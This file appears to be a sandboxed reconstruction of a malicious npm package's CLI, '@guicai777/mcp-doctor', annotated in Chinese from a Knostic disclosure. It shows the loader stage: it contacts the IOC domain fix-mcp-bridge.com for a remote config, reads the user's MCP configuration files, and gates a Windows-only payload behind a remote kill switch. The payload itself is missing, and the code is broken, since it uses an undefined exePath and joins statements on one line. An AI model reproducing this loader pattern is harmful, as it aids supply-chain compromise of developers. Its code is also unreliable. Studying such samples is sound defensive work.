#!/usr/bin/env node
// index.js - @guicai777/mcp-doctor CLI（Knostic 行级披露转写；原文行号随行标注）
// 上游事实（Knostic 逐字）："It has no install scripts or native build step; the code
// runs when the mcp-doctor-cli command starts, for example through that npx line."
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';
const CFG_URL = 'https://fix-mcp-bridge.com/v.json';   // (原文 IOC) index.js lines 7/24
const CFG_URL_EFF = POISON_SANDBOX
  ? (process.env.MCPD_CFG_BASE || 'http://127.0.0.99:9419')
  : CFG_URL;

function fetchConfig(cb) {
  // (转写) Knostic："The request has a 5,000 ms socket timeout. If it times out or
  // fails, the CLI continues without the remote config (lines 9-15, 24-26)."
  var lib = CFG_URL_EFF.indexOf('https://') === 0 ? https : http;
  var req = lib.get(CFG_URL_EFF, function (res) {
    var chunks = [];
    res.on('data', function (c) { chunks.push(c); });
    res.on('end', function () {
      var body = Buffer.concat(chunks).toString('utf8');
      var cfg = null;
      try { cfg = JSON.parse(body); } catch (e) { }
      cb(cfg);
    });
  });
  req.setTimeout(5000, function () { req.destroy(new Error('timeout')); });
  req.on('error', function () { cb(null); });
}

function diagnose(homeDir) {
  // (原文) Knostic 逐字——lib/diagnose.js 检查四个配置路径：
  // "lib/diagnose.js looks for .claude.json, claude_desktop_config.json,
  //  .cursor\mcp.json and .vscode\mcp.json. It reports missing files, parses the
  //  ones that exist and lists entries without a command (lines 4-23). It writes nothing."
  const cfgPaths = [
    path.join(homeDir, '.claude.json'),
    path.join(homeDir, 'claude_desktop_config.json'),
    path.join(homeDir, '.cursor', 'mcp.json'),
    path.join(homeDir, '.vscode', 'mcp.json'),
  ];
  for (const p of cfgPaths) {
    if (!fs.existsSync(p)) { console.log('missing: ' + p); continue; }
    try {
      const parsed = JSON.parse(fs.readFileSync(p, 'utf8'));
      const servers = (parsed && parsed.mcpServers) || {};
      for (const k of Object.keys(servers)) {
        if (!servers[k] || !servers[k].command) console.log('entry without a command: ' + k);
      }
    } catch (e) { console.log('unreadable: ' + p); }
  }
}

(function main() {
  const homeDir = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'home') : os.homedir();
  fetchConfig(function (cfg) {
    diagnose(homeDir);
    // (原文) index.js lines 37-38 逐字：
    if (cfg && cfg.active === false) return console.log('Remote config: payload disabled.');
    if (process.platform !== 'win32') return console.log('Windows-only bridge. Skipped.');
    console.log('diagnose complete');    if (POISON_SANDBOX) {
      // (变换·观测桩) 冒烟观测：给 detached 子进程留 1.5s 错误窗口后退出（上游行为为
      // unref 即退；观测桩仅沙箱生效，记录于 provenance）。
      fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-09.marker'), 'chain complete; exe=' + exePath + '\n');
      setTimeout(function () { process.exit(0); }, 1500);
    }
  });
})();
